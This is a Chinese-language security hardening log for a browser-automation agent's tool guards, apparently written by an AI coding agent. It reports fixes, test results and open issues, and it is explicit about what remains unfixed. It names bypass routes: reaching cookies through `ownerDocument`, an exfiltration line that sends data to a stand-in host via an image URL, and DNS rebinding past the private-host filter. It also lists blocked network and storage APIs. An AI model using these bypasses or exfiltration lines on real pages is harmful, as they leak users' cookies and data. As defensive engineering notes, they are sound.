# 2026-12-15 加固记录（未发版，工作树已改）

口径：只改根因，不叠补丁。每条都给了“改哪、为什么、怎么证明”。
版本未动（仍 27.2.6），因为发版要同步 8 份文档与 `contracts/quality.json`，这一步等你点头再走。

## 一、改了什么

| # | 根因 | 位置 | 改法 |
|---|---|---|---|
| 1 | auto 任务把“除 privacyOf 外”的确认全抹掉 | `guards.js` `checkRisk` | 反转为默认要问：只有工具显式写 `autoOk: true` 才免；`privacyOf` 整段删除 |
| 2 | 同一份“哪些算隐私”的判断被抄了两份（`privacyOf` + 工具 `risk`） | `guards.js` | 只留工具 `risk` 一份；`privacyOf` 是死代码（只在已有 confirm 时才被调用） |
| 3 | 下载链 `start → open` 两步都无确认 | `definitions.js` `browser_data` | 补 `erase` / `start` / `open` 三条 confirm |
| 4 | 读浏览历史零确认 | 同上 | `kind=history` 的 `list/search` 补 confirm |
| 5 | `browser_fetch` 能打本机与云元数据 | `definitions.js` | 加 `privateHost()`：loopback / 10. / 192.168. / 172.16-31 / 169.254 / ::1 / fe80 / fc00 一律 `E_TOOL_BLOCKED`；URL 解析失败按内网处理 |
| 6 | `confirmed` 是调用方随口传的布尔 | `session.turn`、`loop/local.js`、`loop/tool-call.js` | 整条直通拆掉，`confirmed` 在代码里已归零 |
| 7 | 中转 token 走 query | `python/miyu/server.py`、`client.py`、`relay/attach.js`、`relay/reply.js` | 四端统一改 `X-Miyu-Token` 请求头；server 不再读 query |
| 8 | `argsBytes` 按 UTF-16 码元算 | `core/kernel/metrics.js` | 新增 `utf8Bytes()`，64KB 闸门按真实字节 |
| 9 | 工具参数原文进 40 条历史（密码、验证码、JS 源码） | `lib/text.js`、`run.js`、`guards.js` | 工具声明 `secretArgs`，`brief()` 按名字打码成 `••••(n 字)` |
| 10 | eval 凭据拦截是纯文本黑名单，`Reflect.get` / 解构两行绕过 | `browser.page/impl/eval.js` | 运行时闸：`document` 走 Proxy，读 `cookie`/`defaultView`/`ownerDocument` 直接抛；网络与存储入口（fetch/XHR/WebSocket/sendBeacon/importScripts/localStorage/...）作为形参遮蔽成 `undefined` |

## 二、证据

- `node tools/build.mjs` → `bg 221.9KB · page 40.7KB · app 101.1KB · net.worker 16.5KB`（page 40.0→40.7，全部来自 eval 的代理与遮蔽）
- `node tools/gates.mjs` → **37 组全过**
- `node qa/gate-check.mjs`（新增，10 项）→ **全过**：paste / close_tab / eval 外发 / 历史清空 / downloads open / 历史读取 六条在 auto 下都必须问；`autoOk: true` 机制仍可免；5 个内网地址全被拦、公网放行；`utf8Bytes("中")=3`；密码不进历史
- `node /home/user/work/qa/kernel-contract.mjs` → **33 过 0 不过**

## 三、撤回一条上一轮的结论

上一轮第 4 条“`browser_type` 标 safe 导致并发写同一框”**不成立**：`run.js` 的并发判据是 `t.concurrency`，`browser_type` 在 `TOOL_META` 里显式写了 `serial`，`safe` 只影响 `risk = !t.safe` 这个展示字段。已从结论里划掉。

## 四、还没解决的（说清楚，不装作解决了）

1. **eval 仍不是沙箱。** `document.body.ownerDocument.cookie` 这类“从节点绕回真 document”的路径还在；`new Image().src='https://x?'+data` 这种外发也拦不住。要彻底，只有两条路：把它塞进 `sandbox="allow-scripts"`（不带 `allow-same-origin`）的 iframe——代价是再也碰不到页面 DOM；或者 eval 默认关闭、只在用户明确说“跑代码”的那一轮临时开。**这条需要你拍板，我不替你改语义。**
2. **DNS 重绑定**绕过 `privateHost`（`127.0.0.1.nip.io`）。模式匹配挡不住，得在连接层校验解析后的 IP。
3. 确认通道仍然“谁先连谁当”（`attach.js` 不校验 port.name/sender），`setConfirmBus` 还是最后写入者生效。加 WAR 之前必须补。
4. `gates.mjs:802` 报错文件名仍写 `src/core/host.js`（实际读 `core/kernel.js`），`argsBytes` 之外的 33 条旧清单没动。
